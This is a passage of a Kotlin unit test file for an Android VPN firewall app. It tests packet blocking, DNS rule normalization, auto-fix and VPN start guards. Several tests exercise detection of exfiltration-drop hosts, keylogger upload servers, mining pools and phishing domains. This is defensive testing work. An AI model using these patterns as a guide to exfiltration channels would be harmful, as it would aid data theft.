            uid = 12001, rule = baseRule, packet = updatePkt, prefs = lockdownPrefs,
            net = wifiFg, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.AUTO_UPDATE_BLOCKED, updateEval.decision)

        // 4. Push Blocker catches cached push server IP BEFORE Lockdown pass-through
        try {
            RuleEvaluator.clearKnownPushIpsForTesting()
            RuleEvaluator.recordPushServerIp("142.250.71.188")
            assertTrue(RuleEvaluator.isKnownPushServerIp("142.250.71.188"))
            val pushIpPkt = ParsedPacket(
                ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
                sourceIp = "10.215.173.1", destIp = "142.250.71.188",
                sourcePort = 52000, destPort = 443,
                headerLength = 20, payloadOffset = 40, payloadLength = 20, totalLength = 60
            )
            val pushEval = evaluator.evaluatePacket(
                uid = 12001,
                rule = baseRule.copy(blockPushForeground = true),
                packet = pushIpPkt,
                prefs = lockdownPrefs.copy(blockPushGlobal = true),
                net = wifiFg,
                endpoints = emptyList(),
                dnsBlocklist = emptyList()
            )
            assertEquals(PacketDecision.PUSH_BLOCKED, pushEval.decision)
        } finally {
            RuleEvaluator.clearKnownPushIpsForTesting()
        }
    }

    @Test
    fun v20_auditRectification_uidCache_atomicTelemetry_networkMap_and_feedChecks() {
        // 1. FlowUidCache: hit, TTL expiration, and LRU eviction (F-10)
        var fakeClock = 1_000L
        val cache = com.example.vpn.FlowUidCache(maxEntries = 2, ttlMs = 5_000L, clockMs = { fakeClock })
        val k1 = com.example.vpn.FlowUidCache.FlowKey(6, "10.0.0.1", 1000, "1.1.1.1", 443)
        val k2 = com.example.vpn.FlowUidCache.FlowKey(6, "10.0.0.1", 1001, "8.8.8.8", 443)
        val k3 = com.example.vpn.FlowUidCache.FlowKey(17, "10.0.0.1", 1002, "9.9.9.9", 53)
        cache.put(k1, 10100)
        cache.put(k2, 10200)
        assertEquals(10100, cache.get(k1)) // refreshes k1 recency
        cache.put(k3, 10300) // evicts k2 (LRU)
        assertEquals(2, cache.size())
        assertEquals(10100, cache.get(k1))
        org.junit.Assert.assertNull(cache.get(k2))
        assertEquals(10300, cache.get(k3))
        fakeClock += 6_000L
        org.junit.Assert.assertNull(cache.get(k1)) // expired by TTL

        // 2. FirewallRuntimeHub AtomicLong counters flush cleanly (F-09)
        com.example.vpn.FirewallRuntimeHub.resetTelemetryForTesting()
        try {
            com.example.vpn.FirewallRuntimeHub.incrementInspected(blocked = false)
            com.example.vpn.FirewallRuntimeHub.incrementInspected(blocked = true)
            com.example.vpn.FirewallRuntimeHub.recordDnsResolution(fromCache = true, latencyMs = 0L)
            com.example.vpn.FirewallRuntimeHub.recordDnsResolution(fromCache = false, latencyMs = 24L, usedFailover = true)
            com.example.vpn.FirewallRuntimeHub.recordDnsTunnelFlagged()
            com.example.vpn.FirewallRuntimeHub.flushTelemetrySnapshot()

            assertEquals(2L, com.example.vpn.FirewallRuntimeHub.sessionPacketsInspected.value)
            assertEquals(1L, com.example.vpn.FirewallRuntimeHub.sessionPacketsBlocked.value)
            val dns = com.example.vpn.FirewallRuntimeHub.dnsTelemetry.value
            assertEquals(2L, dns.totalQueries)
            assertEquals(1L, dns.cacheHits)
            assertEquals(24L, dns.lastLatencyMs)
            assertEquals(1, dns.dohFailovers)
            assertEquals(1, dns.dnsTunnelsFlagged)
        } finally {
            com.example.vpn.FirewallRuntimeHub.resetTelemetryForTesting()
        }

        // 3. IWLAN (18) -> UNKNOWN, LTE_CA (19) -> GEN_4G (N-02) & OTHER transportDetail label (N-01)
        assertEquals(
            CellularGen.UNKNOWN,
            com.example.vpn.NetworkAndAppMonitor.mapTelephonyNetworkTypeStatic(18)
        )
        assertEquals(
            CellularGen.GEN_4G,
            com.example.vpn.NetworkAndAppMonitor.mapTelephonyNetworkTypeStatic(19)
        )
        val btState = ActiveNetworkState(
            transport = ActiveTransport.OTHER,
            transportDetail = "Bluetooth Tether"
        )
        assertEquals("Bluetooth Tether", btState.badgeLabel)

        // 4. CloudThreatUpdater SHA-256 digest & Auth-Key status classification (F-04)
        assertEquals(
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            com.example.vpn.CloudThreatUpdater.sha256Hex(ByteArray(0))
        )
        assertTrue(com.example.vpn.CloudThreatUpdater.isAuthRequiredStatus("HTTP 403"))
        assertTrue(com.example.vpn.CloudThreatUpdater.isAuthRequiredStatus("HTTP 401"))
        assertFalse(com.example.vpn.CloudThreatUpdater.isAuthRequiredStatus("HTTP 500"))

        // 5. Honest AppLockReadiness gating (F-02)
        val missingBoth = com.example.vpn.AppLockReadiness(hasUsageStatsAccess = false, hasOverlayPermission = false)
        assertFalse(missingBoth.isReadyForBackgroundLock)
        assertTrue(missingBoth.statusMessage.contains("Usage Access"))
        assertTrue(missingBoth.statusMessage.contains("Display Over Other Apps"))
        val ready = com.example.vpn.AppLockReadiness(hasUsageStatsAccess = true, hasOverlayPermission = true)
        assertTrue(ready.isReadyForBackgroundLock)
    }

    @Test
    fun v21_bugHunt_hostBoundaries_streamHoldParity_globalOverrideIsolation_and_dnsNormalization() {
        val evaluator = RuleEvaluator()

        // 1. Host boundary matching prevents false positives on benign domains
        assertFalse(RuleEvaluator.isAutoUpdateHost("quota.example.com"))
        assertFalse(RuleEvaluator.isAutoUpdateHost("data.quota.net"))
        assertTrue(RuleEvaluator.isAutoUpdateHost("ota.vendor.com"))
        assertTrue(RuleEvaluator.isAutoUpdateHost("dl.ota.vendor.com"))

        assertFalse(RuleEvaluator.isStreamCutSignalHost("sidekick.example.com"))
        assertFalse(RuleEvaluator.isStreamCutSignalHost("dropkick.tv"))
        assertTrue(RuleEvaluator.isStreamCutSignalHost("kick.bigo.tv"))
        assertTrue(RuleEvaluator.isStreamCutSignalHost("edge.kick.bigo.tv"))

        assertFalse(RuleEvaluator.isCloudExfilDropHost("notdiscord.com"))
        assertFalse(RuleEvaluator.isCloudExfilDropHost("myfile.io.example.com"))
        assertTrue(RuleEvaluator.isCloudExfilDropHost("discord.com"))
        assertTrue(RuleEvaluator.isCloudExfilDropHost("cdn.discord.com"))

        // 2. isStreamHoldActive consistency between evaluateAppBlockedForCurrentNetwork and evaluatePacket
        val streamPkg = "com.example.live"
        val streamRule = AppRuleEntity(
            packageName = streamPkg,
            uid = 10999,
            appName = "Live",
            isSystemApp = false,
            antiKickEnabled = true,
            bypassLockdown = false
        )
        val lockdownPrefs = FirewallPreferences(
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.LOCKDOWN,
            isLockdownMode = true,
            streamHoldPreserveMediaOnKillSwitch = true
        )
        val wifiFg = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = streamPkg
        )
        assertFalse(evaluator.evaluateAppBlockedForCurrentNetwork(streamRule, lockdownPrefs, wifiFg).first)

        // 3. GLOBAL_OVERRIDE must NEVER bypass Isolation Box Air-Gap
        val isoPkg = "com.example.isolated"
        val isoRule = AppRuleEntity(
            packageName = isoPkg,
            uid = 10888,
            appName = "Isolated",
            isSystemApp = false,
            allowWifi = true
        )
        val isoOverridePrefs = FirewallPreferences(
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.WIFI_ONLY,
            globalRulePrecedence = com.example.data.model.GlobalRulePrecedence.GLOBAL_OVERRIDE,
            isolatedPackages = setOf(isoPkg),
            isolationSessionActive = true,
            isolationAirGapOffline = true
        )
        val isoFg = wifiFg.copy(foregroundPackage = isoPkg)
        assertTrue(evaluator.evaluateAppBlockedForCurrentNetwork(isoRule, isoOverridePrefs, isoFg).first)
        val isoParsed = ParsedPacket(
            ipVersion = 4,
            protocolNumber = 17,
            protocolName = "UDP",
            sourceIp = "10.215.173.1",
            destIp = "93.184.216.34",
            sourcePort = 54321,
            destPort = 443,
            headerLength = 20,
            payloadOffset = 28,
            payloadLength = 32,
            totalLength = 60
        )
        val isoEval = evaluator.evaluatePacket(
            uid = isoRule.uid,
            rule = isoRule,
            packet = isoParsed,
            prefs = isoOverridePrefs,
            net = isoFg,
            endpoints = emptyList(),
            dnsBlocklist = emptyList()
        )
        assertEquals(PacketDecision.ISOLATION_BLOCKED, isoEval.decision)

        // 4. DNS rule normalization strips scheme, wildcard, port, path, query, fragment, trailing dot
        assertEquals(
            "ads.example.com",
            com.example.data.repository.FirewallRepository.normalizeDnsRuleInput("https://*.ads.example.com:8443/banner?x=1#top")
        )
        assertEquals(
            "ads.example.com",
            com.example.data.repository.FirewallRepository.normalizeDnsRuleInput("ads.example.com.")
        )
        assertEquals(
            "185.220.101.0/24",
            com.example.data.repository.FirewallRepository.normalizeDnsRuleInput("185.220.101.0/24")
        )
        assertEquals(
            "2606:4700::/32",
            com.example.data.repository.FirewallRepository.normalizeDnsRuleInput("2606:4700::/32")
        )
        assertEquals(
            "2001:db8::1",
            com.example.data.repository.FirewallRepository.normalizeDnsRuleInput("[2001:db8::1]:443")
        )
        assertEquals(
            "2001:db8::1",
            com.example.data.repository.FirewallRepository.normalizeDnsRuleInput("2001:db8::1")
        )
        assertEquals(
            "1.2.3.4",
            com.example.data.repository.FirewallRepository.normalizeDnsRuleInput("http://1.2.3.4:8080/api")
        )
    }

    @Test
    fun v22_totalScanEngine_flagsFlaws_andAutoFixNeverTogglesVpn() {
        val prefs = FirewallPreferences(
            isFirewallEnabled = false,
            humanOnlyVpnControl = false,
            humanVpnTargetOn = false,
            lastHumanVpnToggleMs = 12345L,
            adBlockerGlobalEnabled = false,
            blockBackgroundTrackersGlobal = false,
            dohEnabled = false,
            ipv6LeakProtection = false,
            blockPushGlobal = false,
            wifiEvilTwinMonitorEnabled = false
        )
        val bypassedRule = AppRuleEntity(
            packageName = "com.example.bypass",
            uid = 10501,
            appName = "Bypass App",
            isSystemApp = false,
            applyRules = false,
            allowAdsOverride = true,
            bypassLockdown = true,
            lockdownEssentialOnly = false
        )
        val weakWifi = com.example.vpn.WifiSecurityReport(
            isConnectedToWifi = true,
            securityLevel = com.example.vpn.WifiSecurityLevel.HIGH,
            vulnerabilities = listOf(
                com.example.vpn.WifiVulnerability(
                    id = "legacy_tkip",
                    title = "Legacy TKIP",
                    severity = com.example.vpn.WifiSecurityLevel.HIGH,
                    cveOrRef = "TKIP",
                    explanation = "Weak legacy cipher.",
                    mitigation = "Switch to WPA3."
                )
            )
        )
        val report = com.example.vpn.TotalScanEngine.evaluateSnapshot(
            prefs = prefs,
            appRules = listOf(bypassedRule),
            isVpnRunning = false,
            hasVpnConsent = false,
            permissions = com.example.ui.PermissionReadinessState(
                hasUsageAccess = false,
                isBatteryUnrestricted = false
            ),
            appLockReadiness = com.example.vpn.AppLockReadiness(
                hasUsageStatsAccess = false,
                hasOverlayPermission = false
            ),
            activeNetwork = ActiveNetworkState(transport = ActiveTransport.WIFI),
            wifiReport = weakWifi,
            competingVpnCount = 1
        )

        val ids = report.flaws.map { it.id }.toSet()
        assertTrue(ids.contains("vpn_human_only_off"))
        assertTrue(ids.contains("vpn_runtime_off"))
        assertTrue(ids.contains("fw_adblocker_off"))
        assertTrue(ids.contains("apps_bypassed_rules"))
        assertTrue(ids.contains("wifi_network_weak"))
        assertFalse(report.flaws.first { it.id == "vpn_runtime_off" }.canAutoFix)

        val fixed = com.example.vpn.TotalScanEngine.applyAllAutoFixes(
            prefs = prefs,
            appRules = listOf(bypassedRule),
            flaws = report.flaws
        )
        assertTrue(fixed.fixedCount > 0)
        assertTrue(fixed.updatedPrefs.humanOnlyVpnControl)
        assertTrue(fixed.updatedPrefs.adBlockerGlobalEnabled)
        assertTrue(fixed.updatedPrefs.dohEnabled)
        assertTrue(fixed.updatedPrefs.blockPushGlobal)
        assertTrue(fixed.updatedRules.first().applyRules)
        assertFalse(fixed.updatedRules.first().allowAdsOverride)
        assertTrue(fixed.updatedRules.first().lockdownEssentialOnly)
        // Strict human-only VPN invariant: Auto-Fix NEVER flips VPN ON/OFF target state
        assertFalse(fixed.updatedPrefs.isFirewallEnabled)
        assertFalse(fixed.updatedPrefs.humanVpnTargetOn)
        assertEquals(12345L, fixed.updatedPrefs.lastHumanVpnToggleMs)
    }

    @Test
    fun v22_settingsResetCatalog_isScoped_andPreservesVpnTargetAndVault() {
        val custom = FirewallPreferences(
            isFirewallEnabled = true,
            humanVpnTargetOn = true,
            lastHumanVpnToggleMs = 99999L,
            humanOnlyVpnControl = false,
            pinVaultEnabled = true,
            pinHash = "secret_hash",
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.WIFI_ONLY,
            blockPushGlobal = true,
            dohEnabled = false,
            theme = AppThemeOption.ARCTIC_FROST
        )

        val afterHomeReset = com.example.data.model.SettingsResetCatalog.resetPreferences(
            custom,
            com.example.data.model.ResetScope.PAGE_HOME
        )
        assertEquals(FirewallPreferences().networkOnlyMode, afterHomeReset.networkOnlyMode)
        assertEquals(FirewallPreferences().blockPushGlobal, afterHomeReset.blockPushGlobal)
        // Unrelated settings & VPN state preserved
        assertEquals(AppThemeOption.ARCTIC_FROST, afterHomeReset.theme)
        assertFalse(afterHomeReset.dohEnabled)
        assertTrue(afterHomeReset.pinVaultEnabled)
        assertEquals("secret_hash", afterHomeReset.pinHash)
        assertTrue(afterHomeReset.isFirewallEnabled)
        assertTrue(afterHomeReset.humanVpnTargetOn)
        assertEquals(99999L, afterHomeReset.lastHumanVpnToggleMs)

        val afterVpnLockReset = com.example.data.model.SettingsResetCatalog.resetPreferences(
            custom,
            com.example.data.model.ResetScope.FN_VPN_HUMAN_LOCK
        )
        assertTrue(afterVpnLockReset.humanOnlyVpnControl)
        assertEquals(com.example.data.model.NetworkOnlyMode.WIFI_ONLY, afterVpnLockReset.networkOnlyMode)
        assertTrue(afterVpnLockReset.isFirewallEnabled)
        assertTrue(afterVpnLockReset.humanVpnTargetOn)
    }

    @Test
    fun v22_backupPayload_includesNewV4Fields_andOmitsVpnPowerState() {
        val prefs = FirewallPreferences(
            isFirewallEnabled = true,
            humanVpnTargetOn = true,
            humanOnlyVpnControl = true,
            networkOnlyMode = com.example.data.model.NetworkOnlyMode.SIM1_ONLY,
            globalRulePrecedence = com.example.data.model.GlobalRulePrecedence.GLOBAL_OVERRIDE,
            blockPushGlobal = true
        )
        val rule = AppRuleEntity(
            packageName = "com.example.app",
            uid = 10444,
            appName = "Sample App",
            isSystemApp = false,
            followGlobalMode = false
        )
        val json = com.example.data.repository.FirewallRepository.buildNonSensitiveSettingsPayloadJson(
            prefs = prefs,
            rules = listOf(rule),
            endpoints = emptyList(),
            customDns = emptyList()
        )
        assertTrue(json.contains("\"networkOnlyMode\":\"SIM1_ONLY\""))
        assertTrue(json.contains("\"globalRulePrecedence\":\"GLOBAL_OVERRIDE\""))
        assertTrue(json.contains("\"humanOnlyVpnControl\":true"))
        assertTrue(json.contains("\"followGlobalMode\":false"))
        assertFalse(json.contains("\"isFirewallEnabled\""))
        assertFalse(json.contains("\"humanVpnTargetOn\""))
        assertFalse(json.contains("\"lastHumanVpnToggleMs\""))
    }

    @Test
    fun v23_vpnStopGuards_and_sealedDebugMode() {
        // 1. Sealed debug mode invariant: BuildConfig.DEBUG must strictly be false
        assertFalse("Debug mode must be sealed to false", com.example.BuildConfig.DEBUG)

        // 2. Explicit human slider start is always allowed
        assertTrue(
            com.example.vpn.NetFvpVpnService.shouldAllowStart(
                action = com.example.vpn.NetFvpVpnService.ACTION_START_HUMAN,
                stopRequested = true,
                humanOnlyLock = true,
                humanVpnTargetOn = false,
                isFirewallEnabled = false
            )
        )

        // 3. After user turns VPN OFF (stopRequested = true), automatic/alarm/sticky starts are rejected
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldAllowStart(
                action = com.example.vpn.NetFvpVpnService.ACTION_START,
                stopRequested = true,
                humanOnlyLock = false,
                humanVpnTargetOn = true,
                isFirewallEnabled = true
            )
        )
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldAllowStart(
                action = null,
                stopRequested = true,
                humanOnlyLock = false,
                humanVpnTargetOn = true,
                isFirewallEnabled = true
            )
        )

        // 4. With Human-Only Lock ON and target OFF, automatic/sticky/Always-On starts are rejected
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldAllowStart(
                action = com.example.vpn.NetFvpVpnService.ACTION_START,
                stopRequested = false,
                humanOnlyLock = true,
                humanVpnTargetOn = false,
                isFirewallEnabled = true
            )
        )
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldAllowStart(
                action = null,
                stopRequested = false,
                humanOnlyLock = true,
                humanVpnTargetOn = false,
                isFirewallEnabled = true
            )
        )

        // 5. Sticky null restart with firewall disabled is rejected even when Human-Only Lock is OFF
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldAllowStart(
                action = null,
                stopRequested = false,
                humanOnlyLock = false,
                humanVpnTargetOn = false,
                isFirewallEnabled = false
            )
        )

        // 6. Boot/watchdog start is allowed ONLY when lock is OFF and stop was not requested
        assertTrue(
            com.example.vpn.NetFvpVpnService.shouldAllowStart(
                action = com.example.vpn.NetFvpVpnService.ACTION_START,
                stopRequested = false,
                humanOnlyLock = false,
                humanVpnTargetOn = false,
                isFirewallEnabled = false
            )
        )

        // 7. onDestroy resurrection guard never restarts after user stop or under human-only lock
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldResurrectOnDestroy(
                humanOnlyLock = false,
                stopRequested = true,
                isFirewallEnabled = true,
                revokedBySystem = false,
                preventAutoDisconnect = true,
                autoReconnectOnRevoke = true
            )
        )
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldResurrectOnDestroy(
                humanOnlyLock = true,
                stopRequested = false,
                isFirewallEnabled = true,
                revokedBySystem = false,
                preventAutoDisconnect = true,
                autoReconnectOnRevoke = true
            )
        )
        assertFalse(
            com.example.vpn.NetFvpVpnService.shouldResurrectOnDestroy(
                humanOnlyLock = false,
                stopRequested = false,
                isFirewallEnabled = false,
                revokedBySystem = false,
                preventAutoDisconnect = true,
                autoReconnectOnRevoke = true
            )
        )
        // Unexpected non-revoked kill with lock OFF & armed may resurrect
        assertTrue(
            com.example.vpn.NetFvpVpnService.shouldResurrectOnDestroy(
                humanOnlyLock = false,
                stopRequested = false,
                isFirewallEnabled = true,
                revokedBySystem = false,
                preventAutoDisconnect = false,
                autoReconnectOnRevoke = false
            )
        )
    }

    @Test
    fun v24_streamHoldShieldMode_allGuards_and_watchdogSealing() {
        RuleEvaluator.clearKnownPushIpsForTesting()
        val evaluator = RuleEvaluator()
        val baseRule = AppRuleEntity(
            packageName = "com.live.stream.test",
            uid = 12345,
            appName = "LiveStream",
            isSystemApp = false,
            isLivestreamSafe = true,
            allowWifi = true,
            allowForeground = true,
            allowBackground = true
        )
        val fgWifi = ActiveNetworkState(
            transport = ActiveTransport.WIFI,
            isScreenOn = true,
            foregroundPackage = baseRule.packageName
        )
        val streamPrefs = FirewallPreferences(
            streamHoldShieldModeEnabled = true,
            streamHoldAntiMiningEnabled = true,
            streamHoldAntiFtpHackEnabled = true,
            streamHoldAntiPopupEnabled = true,
            streamHoldInsecurePortBlock = true,
            streamHoldAntiApiDisconnectEnabled = true,
            antiKeyloggerEnabled = true,
            adBlockerGlobalEnabled = false,
            blockForegroundTrackersGlobal = false,
            blockBackgroundTrackersGlobal = false,
            blockPlaintextHttp = false,
            blockPushGlobal = false
        )
        val basePkt = ParsedPacket(
            ipVersion = 4, protocolNumber = 6, protocolName = "TCP",
            sourceIp = "10.215.173.1", destIp = "93.184.216.34",
            sourcePort = 54123, destPort = 443,
            headerLength = 20, payloadOffset = 40, payloadLength = 64, totalLength = 104
        )

        // 1. Anti-Mining (domain + stratum port 3333)
        val mineRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(destPort = 3333, tlsSniDomain = "pool.supportxmr.com"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("CRYPTO_MINING_BLOCKED", mineRes.threatCategory)

        // 2. Anti-FTP Hack (port 21 + ftp.* host)
        val ftpRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(destPort = 21, tlsSniDomain = "ftp.legacy.example"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("FTP_HACK_BLOCKED", ftpRes.threatCategory)

        // 3. Anti-Keylogger
        val keylogRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(tlsSniDomain = "upload.keylog-server.net"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("KEYLOGGER_BLOCKED", keylogRes.threatCategory)

        // 4. Anti-Fingerprint (global even when per-app flag is off)
        val fpRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(tlsSniDomain = "api.fpjs.io"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("FINGERPRINT_BLOCKED", fpRes.threatCategory)

        // 5. Popup & Overlay Blocker
        val popupRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(tlsSniDomain = "cdn.popads.net"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("POPUP_BLOCKED", popupRes.threatCategory)

        // 6. Anti-Phishing
        val phishRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(tlsSniDomain = "secure-bank-login.example.com"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("HOMOGRAPH_PHISHING", phishRes.threatCategory)

        // 7. Insecure Connection (HTTP 80) & Insecure Port (23 Telnet / 3306 MySQL / 6379 Redis)
        val httpRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(destPort = 80),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("INSECURE_CONNECTION_BLOCKED", httpRes.threatCategory)

        val portRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(destPort = 6379),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = emptyList()
        )
        assertEquals("INSECURE_PORT_BLOCKED", portRes.threatCategory)

        // 8. Ads & FG/BG Trackers forced blocked even when global toggles drifted OFF
        val adList = listOf(
            DnsBlocklistEntity(domain = "ads.sample.test", category = BlocklistCategory.ADS.name, isEnabled = true),
            DnsBlocklistEntity(domain = "track.sample.test", category = BlocklistCategory.TRACKERS.name, isEnabled = true)
        )
        val adRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(tlsSniDomain = "ads.sample.test"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.AD_BLOCKED, adRes.decision)

        val fgTrackRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(tlsSniDomain = "track.sample.test"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.FG_TRACKER_BLOCKED, fgTrackRes.decision)

        // 9. Legitimate HTTPS live media stays ALLOWED (anti-cut!)
        val liveMediaRes = evaluator.evaluatePacket(
            uid = baseRule.uid, rule = baseRule,
            packet = basePkt.copy(destPort = 443, tlsSniDomain = "live-video.example-cdn.net"),
            prefs = streamPrefs, net = fgWifi, endpoints = emptyList(), dnsBlocklist = adList
        )
        assertEquals(PacketDecision.ALLOWED, liveMediaRes.decision)

        // 10. Watchdog auto-assigns most secure zero-log DoH VPN profile & seals drift WITHOUT touching human VPN slider
        val drifted = FirewallPreferences(
            isFirewallEnabled = false,
            humanVpnTargetOn = false,
            lastHumanVpnToggleMs = 12345L,
            dohEnabled = false,
            dohProvider = DohProvider.CLOUDFLARE,
            allowPlaintextDnsFallback = true,
            adBlockerGlobalEnabled = false,
            blockForegroundTrackersGlobal = false,
            blockBackgroundTrackersGlobal = false,
            blockPushGlobal = false,
            antiTapjackingEnabled = false,
            antiKeyloggerEnabled = false,
            vpnStrictZeroLogMode = false,
            streamHoldShieldModeEnabled = false
        )
        val hardened = com.example.vpn.StreamHoldWatchdogEngine.applyHardenedStreamHoldProfile(drifted)
        assertEquals(DohProvider.MULLVAD_ADBLOCK, hardened.dohProvider)
        assertTrue(hardened.dohEnabled)
        assertFalse(hardened.allowPlaintextDnsFallback)
        assertTrue(hardened.vpnStrictZeroLogMode)
        assertTrue(hardened.streamHoldShieldModeEnabled)
        // Human-only slider MUST remain untouched!
        assertFalse(hardened.isFirewallEnabled)
        assertFalse(hardened.humanVpnTargetOn)
        assertEquals(12345L, hardened.lastHumanVpnToggleMs)

        // 11. Watchdog auditAndSeal detects drift, seals livestream app rules, detects network drop, and preserves slider
        val sealRes = com.example.vpn.StreamHoldWatchdogEngine.auditAndSeal(
            prefs = drifted,
            appRules = listOf(baseRule),
            isVpnRunning = false,
            activeNetwork = ActiveNetworkState(transport = ActiveTransport.NONE),
            nowMs = 50000L
        )
        assertTrue(sealRes.report.sealedCount > 0)
        assertTrue(sealRes.report.networkDropped)
        assertTrue(sealRes.updatedRules.first().streamHoldEnabled)
        assertTrue(sealRes.updatedRules.first().antiKickEnabled)
        assertTrue(sealRes.updatedRules.first().antiBlockEnabled)
        assertFalse(sealRes.updatedPrefs.isFirewallEnabled)
        assertFalse(sealRes.updatedPrefs.humanVpnTargetOn)
        assertEquals(12345L, sealRes.updatedPrefs.lastHumanVpnToggleMs)
    }
}
